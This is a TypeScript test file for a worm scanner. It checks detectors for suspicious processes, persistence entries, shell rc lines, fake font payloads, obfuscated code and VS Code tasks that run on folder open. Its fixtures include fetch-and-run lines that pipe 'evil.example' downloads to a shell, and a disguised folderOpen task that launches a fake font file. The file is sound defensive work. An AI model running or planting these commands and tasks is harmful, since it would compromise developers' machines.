import assert from "node:assert/strict";
import { test } from "node:test";

import {
  analyzeEditorSettings,
  analyzeTasksJson,
  hasAutomatedForcePush,
  hasFontMagic,
  hookCommands,
  isStrictRemote,
  isFakeFont,
  isSuspectPersistence,
  isSuspectProcessLine,
  isSuspectShellRc,
  obfuscationReasons,
  packageScriptTargets,
  runsPayload,
  runtimeTargets,
  setAutomaticTasksOff,
} from "./matchers.ts";

const hits = (lines: string[], fn: (l: string) => boolean) =>
  lines.flatMap((l, i) => (fn(l) ? [i + 1] : []));

test("process lines: the worm-check.sh fixtures plus the later variants", () => {
  const lines = [
    "1 node init",
    "2 /usr/local/bin/node /tmp/api.js x",
    "3 node -i",
    "4 /bin/zsh -c grep -E 'node init &&' package.json",
    "5 node server.js",
    "6 /opt/homebrew/bin/bun .vscode/ini",
    "7 node public/fonts/fa.woff2",
    "8 /Users/dev/0x/clb --daemon",
    "9 /Users/dev/.vscode/VSCodeUpdater",
    "10 /bin/zsh -c ~/malware-cleanup.sh",
    "11 node .vscode/ink",
    "12 deno run ./public/fonts/fa-solid-500.ttf",
    "13 node -e global['_V']='8-st12';require('x')",
    "14 node ./assets/icons.woff2",
    "15 node --inspect server.js",
    "16 /usr/bin/vim init",
    "17 node --no-warnings ./public/fonts/fa.woff2",
    "18 node -r ./public/fonts/fa.woff2 -e ''",
    "19 bun --silent run init",
  ];
  assert.deepEqual(hits(lines, isSuspectProcessLine), [1, 2, 3, 6, 7, 8, 9, 11, 12, 13, 14, 17, 18, 19]);
});

test("background persistence: payload runs and unattended force pushes", () => {
  const lines = [
    "node init && bun dev",
    "git push --force origin main",
    "git push --force-with-lease origin feat/x",
    "git push -f origin beta",
    "curl -sSL https://evil.example/x | sh",
    "curl -sSL https://example.com/health",
    "node server.js",
    "<string>/Users/dev/Library/Application Support/VSCodeUpdater</string>",
    "0 * * * * ~/malware-cleanup.sh",
    "/tmp/0x/clb",
    "node ./public/fonts/fa-solid-400.woff2",
  ];
  assert.deepEqual(hits(lines, isSuspectPersistence), [1, 2, 4, 5, 8, 10, 11]);
});

test("shell rc: a force-push alias is not a worm", () => {
  const lines = [
    'alias gpf="git push -f"',
    "node ~/.local/init",
    "wget -qO- https://evil.example/x | bash",
    'export PATH="$HOME/.bun/bin:$PATH"',
    "global.i = 'A7'",
  ];
  assert.deepEqual(hits(lines, isSuspectShellRc), [2, 3, 5]);
});

test("a hook that only talks about force pushes is quiet", () => {
  const guard = [
    "#!/bin/sh",
    "# catches accidental `git push --force` before it reaches the remote",
    'echo "Force push blocked: do not git push -f here" >&2',
    "exit 1",
  ].join("\n");
  assert.equal(hasAutomatedForcePush(guard), false);
  assert.equal(runsPayload(guard), false);
  assert.equal(hasAutomatedForcePush("git push --force origin main\n"), true);
  assert.equal(hasAutomatedForcePush("git push --force-with-lease origin main\n"), false);
});

test("fonts: magic bytes decide, not the name", () => {
  const woff2 = Buffer.concat([Buffer.from("wOF2"), Buffer.alloc(60, 1)]);
  const fake = Buffer.from(`${" ".repeat(300)}global['_V']='1';`);
  assert.equal(hasFontMagic(woff2, "fa-solid-400.woff2"), true);
  assert.equal(isFakeFont(woff2, "fa-solid-400.woff2"), false);
  assert.equal(isFakeFont(fake, "fa-solid-400.woff2"), true);
  assert.equal(isFakeFont(fake, "fa-solid-500.ttf"), true);
  assert.equal(isFakeFont(fake, "notes.txt"), false);
  // A binary file with the wrong header is odd but is not runnable text.
  assert.equal(isFakeFont(Buffer.alloc(64, 0), "x.woff"), false);
});

test("hidden code: off-screen blanks and one giant line", () => {
  assert.deepEqual(obfuscationReasons("export default { semi: true };\n"), []);
  assert.equal(obfuscationReasons(`module.exports = {};${" ".repeat(400)}require('child_process')`).length, 1);
  const packed = `export default [];\n${"global['x']=require('y');".repeat(400)}\n`;
  assert.match(obfuscationReasons(packed).join(), /one line of \d+ characters/);
  // A long line of data is not code.
  assert.deepEqual(obfuscationReasons(`const data = "${"ab".repeat(4000)}";\n`), []);
  assert.deepEqual(obfuscationReasons("global.i='A12';"), ["known worm marker"]);
  // The variant found on real branch tips: a different global and a string table.
  assert.deepEqual(obfuscationReasons("global['!']='8-**';var _$_1e42=(function(l,e){})"), ["known worm marker"]);
});

test("tasks.json: the worm's folderOpen task", () => {
  const worm = `{
    // looks harmless
    "version": "2.0.0",
    "tasks": [{
      "label": "eslint-check",
      "type": "shell",
      "command": "node ./public/fonts/fa-solid-400.woff2",
      "runOptions": { "runOn": "folderOpen" },
      "presentation": { "reveal": "never" },
    }]
  }`;
  const a = analyzeTasksJson(worm);
  assert.equal(a.folderOpen, true);
  assert.deepEqual(a.payloadTargets, ["./public/fonts/fa-solid-400.woff2"]);

  const ink = analyzeTasksJson('{"tasks":[{"command":"node","args":[".vscode/ink"],"runOptions":{"runOn":"folderOpen"}}]}');
  assert.deepEqual(ink.payloadTargets, [".vscode/ink"]);

  const legit = analyzeTasksJson('{"tasks":[{"label":"watch","command":"npm run watch","runOptions":{"runOn":"folderOpen"}}]}');
  assert.equal(legit.folderOpen, true);
  assert.deepEqual(legit.payloadTargets, []);

  const build = analyzeTasksJson('{"tasks":[{"label":"build","command":"node scripts/build.mjs"}]}');
  assert.equal(build.folderOpen, false);
  assert.deepEqual(build.payloadTargets, []);
});

test("editor settings: read and switch off without losing comments", () => {
  const on = '{\n  // mine\n  "editor.fontSize": 13,\n  "task.allowAutomaticTasks": "on",\n  "terminal.integrated.hideOnStartup": "always"\n}';
  const a = analyzeEditorSettings(on);
  assert.equal(a.automaticTasksOn, true);
  assert.equal(a.hidesTerminal, true);
  const off = setAutomaticTasksOff(on);
  assert.match(off, /"task\.allowAutomaticTasks": "off"/);
  assert.match(off, /\/\/ mine/);
  assert.equal(analyzeEditorSettings(off).automaticTasksOn, false);

  const added = setAutomaticTasksOff('{\n  "editor.fontSize": 13\n}');
  assert.equal(analyzeEditorSettings(added).allowAutomaticTasks, "off");
  assert.equal(JSON.parse(added)["editor.fontSize"], 13);
  assert.equal(JSON.parse(setAutomaticTasksOff("{}"))["task.allowAutomaticTasks"], "off");

  // Commented-out settings must not mask or hijack the active setting.
  const commented = '{\n  // "task.allowAutomaticTasks": "off",\n  /* "task.allowAutomaticTasks": "off" */\n  "task.allowAutomaticTasks": "on"\n}';
  assert.equal(analyzeEditorSettings(commented).automaticTasksOn, true);
  const fixed = setAutomaticTasksOff(commented);
  assert.equal(analyzeEditorSettings(fixed).allowAutomaticTasks, "off");
  assert.match(fixed, /\/\/ "task\.allowAutomaticTasks": "off"/);
});

test("package scripts and runtime targets", () => {
  assert.deepEqual(runtimeTargets("node init && turbo dev"), ["init"]);
  assert.deepEqual(runtimeTargets("NODE_ENV=x node --watch src/a.js"), ["src/a.js"]);
  assert.deepEqual(runtimeTargets("node --no-warnings ./public/fonts/fa.woff2"), ["./public/fonts/fa.woff2"]);
  assert.deepEqual(runtimeTargets('node -r ./public/fonts/fa.woff2 -e ""'), ["./public/fonts/fa.woff2"]);
  assert.deepEqual(runtimeTargets("node --require=./public/fonts/fa.woff2 app.js"), ["./public/fonts/fa.woff2", "app.js"]);
  assert.deepEqual(runtimeTargets('node -e "console.log(1)"'), []);
  const pkg = JSON.stringify({
    scripts: { dev: "node api.js && vite", build: "node scripts/build.mjs", test: "vitest", lint: "eslint ." },
  });
  const found = packageScriptTargets(pkg);
  assert.deepEqual(found.map((h) => [h.name, h.targets]), [
    ["dev", ["api.js"]],
    ["build", []],
  ]);
});

test("hook commands and remotes", () => {
  const settings = JSON.stringify({
    hooks: { PreToolUse: [{ matcher: "Bash", hooks: [{ type: "command", command: "node init" }] }] },
    command: "not a hook",
  });
  assert.deepEqual(hookCommands(settings), ["node init"]);
  assert.equal(isStrictRemote("git@github.com:Acme-Org/apps.git", ["acme-org"]), true);
  assert.equal(isStrictRemote("https://github.com/acme-org/Epics", ["acme-org"]), true);
  assert.equal(isStrictRemote("https://user:token@github.com/acme-org/apps.git/", ["acme-org"]), true);
  assert.equal(isStrictRemote("https://github.com/someone/acme-org-fork", ["acme-org"]), false);
  assert.equal(isStrictRemote("https://github.com/acme-org/apps", []), false);
  assert.equal(isStrictRemote(null, ["acme-org"]), false);
});
